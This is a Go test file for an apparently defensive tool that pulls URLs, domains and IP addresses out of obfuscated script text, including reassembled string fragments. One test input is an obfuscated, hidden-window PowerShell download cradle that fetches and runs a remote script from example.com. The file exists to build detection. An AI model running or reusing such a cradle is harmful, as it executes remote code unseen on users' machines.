package unmask

import (
	"fmt"
	"slices"
	"strings"
	"testing"
	"time"
)

func TestIOCsBesideEachOther(t *testing.T) {
	for text, want := range map[string]string{
		"http://a.example.com http://a.example.com.b.example.net/x":    "[{url http://a.example.com} {url http://a.example.com.b.example.net/x}]",
		"192.0.2.1 192.0.2.10 192.0.2.1.example.com":                   "[{domain example.com} {ipv4 192.0.2.1} {ipv4 192.0.2.10}]",
		"a_b.example.com é.example.com -c.example.com_ d.example.com.": "[{domain d.example.com} {domain example.com}]",
		"http://localhost/x,":    "[{url http://localhost/x}]",
		"999.0.2.1.example.com":  "[{domain 999.0.2.1.example.com}]",
		"(HTTPS://Example.com/)": "[{url HTTPS://Example.com/}]",
	} {
		if got := fmt.Sprint(extractIOCs([]string{text})); got != want {
			t.Errorf("%q\n got %s\nwant %s", text, got, want)
		}
	}
}

// tooLong reports that d is over five seconds, or ten times that with the race
// detector, on a machine as fast as the one the limit was set on.
func tooLong(d time.Duration) bool {
	limit := 5.0
	if underRace() {
		limit *= 10
	}
	return d.Seconds() > limit && d.Seconds() > limit*slowdown()
}

func TestManyIOCs(t *testing.T) {
	const n = 20000
	var b strings.Builder
	for i := range n {
		fmt.Fprintf(&b, "http://h%d.example.com/ 10.0.%d.%d h%d.example.net\n", i, i>>8, i&255, i)
	}
	start := time.Now()
	if got := len(extractIOCs([]string{b.String()})); got != 3*n {
		t.Errorf("%d indicators, want %d", got, 3*n)
	}
	if d := time.Since(start); tooLong(d) {
		t.Errorf("took %v", d)
	}
}

// A piece of a string that is put together from several is no indicator of its
// own once a later text shows the whole.
func TestPiecesOfIndicators(t *testing.T) {
	tests := []struct {
		name  string
		texts []string
		want  string
	}{
		{"end of a host", []string{`iwr ('http://exam'+'ple.com')`, `iwr 'http://example.com'`}, "url http://example.com"},
		{"end of an address", []string{`ping ('192.0.2.1' + '0')`, `ping '192.0.2.10'`}, "ipv4 192.0.2.10"},
		{"start of a host", []string{`iwr ('http://example.co'+'m/a')`, `iwr 'http://example.com/a'`}, "url http://example.com/a"},
		{"three pieces", []string{`ping (("ex")+("ample.co")+"m")`, `ping "example.com"`}, "domain example.com"},
		{"quotes in a string", []string{`iex 'ping (''exa''+''mple.com'')'`, `ping ('exa'+'mple.com')`, `ping 'example.com'`}, "domain example.com"},
		{"operands of -f", []string{`iwr ('{1}{0}' -f 'mple.com/a','http://exa')`, `iwr 'http://example.com/a'`}, "url http://example.com/a"},
		{"piece of a type", []string{`'Syst'+'em.Net'+'.WebClient'`, `'System.Net.WebClient'`}, ""},

		{"stands elsewhere", []string{`iwr ('http://exam'+'ple.com'); ping ple.com`, `iwr 'http://example.com'; ping ple.com`}, "domain ple.com, url http://example.com"},
		{"put together too", []string{`ping ('exam'+'ple.com'); ping ('ple.'+'com')`, `ping 'example.com'; ping 'ple.com'`}, "domain example.com, domain ple.com"},
		{"host of the whole", []string{`iwr ('http://'+'example.com'+'/a')`, `iwr 'http://example.com/a'`}, "domain example.com, url http://example.com/a"},
		{"a list", []string{`$c='ple.com','x'; iex $p`, `ping example.com`}, "domain example.com, domain ple.com"},
		{"joined to a variable", []string{`ping ('ple.com'+$x); iex $p`, `ping example.com`}, "domain example.com, domain ple.com"},

		{"never put together", []string{`ping ($x+'exa'+'mple.com')`}, "domain mple.com"},
		{"still in pieces", []string{`iex 'ping (''exa''+''mple.com'')'`, `ping ('exa'+'mple.com')`}, "domain mple.com"},
		{"whole only before", []string{`ping example.com`, `ping ('exa'+'mple.com')`}, "domain example.com, domain mple.com"},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			var got []string
			for _, i := range extractIOCs(tt.texts) {
				got = append(got, i.Kind+" "+i.Value)
			}
			if s := strings.Join(got, ", "); s != tt.want {
				t.Errorf("got %q, want %q", s, tt.want)
			}
		})
	}
}

func TestPiecesOfIndicatorsRun(t *testing.T) {
	r := Run(`cmd /c "set x=IEX (New-Object Net.WebClient).('Down'+'loadString').Invoke(('ht{0}://exa'+'mple.com/a.ps1') -f 'tp')&& powershell -w hidden iex $env:x"`, Options{})
	if want := []IOC{{"url", "http://example.com/a.ps1"}}; !slices.Equal(r.IOCs, want) {
		t.Errorf("got %v, want %v", r.IOCs, want)
	}
}

// Many pieces, each of a whole of its own, and one long name that has many of
// them in it many times.
func TestManyPieces(t *testing.T) {
	n := 60_000
	if underRace() {
		n /= 10
	}
	var pieces, wholes strings.Builder
	for i := range n {
		fmt.Fprintf(&pieces, "'exa'+'mple%d.com';", i)
		fmt.Fprintf(&wholes, "'example%d.com';", i)
	}
	for i := range 500 {
		fmt.Fprintf(&pieces, "'x.'+'a.co%s';", strings.Repeat(".a.co", i))
	}
	wholes.WriteString("x" + strings.Repeat(".a.co", n))
	start := time.Now()
	got := extractIOCs([]string{pieces.String(), wholes.String()})
	if d := time.Since(start); tooLong(d) {
		t.Errorf("took %v", d)
	}
	if len(got) != n+1 {
		t.Errorf("%d indicators, want %d", len(got), n+1)
	}
}
